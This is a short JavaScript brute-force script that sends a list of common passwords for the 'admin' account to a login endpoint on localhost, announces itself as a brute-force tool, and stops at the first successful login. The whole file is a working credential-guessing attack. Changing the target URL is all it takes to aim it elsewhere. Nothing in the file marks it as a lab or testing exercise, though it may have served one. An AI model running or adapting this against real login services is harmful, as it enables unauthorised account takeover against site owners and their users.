const passwords = ["123456", "password", "admin123", "qwerty", "welcome1", "letmein", "admin2026", "root", "pass123", "test1234", "SuperSecret@2026"];

(async () => {
  for (const password of passwords) {
    const res = await fetch("http://127.0.0.1:3000/login", {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "NodeJS-BruteForce-Script/1.0" },
      body: new URLSearchParams({ username: "admin", password })
    });
    console.log(res.status === 200 ? `[+] SUCCESS: ${password}` : `[-] FAILED: ${password}`);
    if (res.status === 200) break;
  }
})();
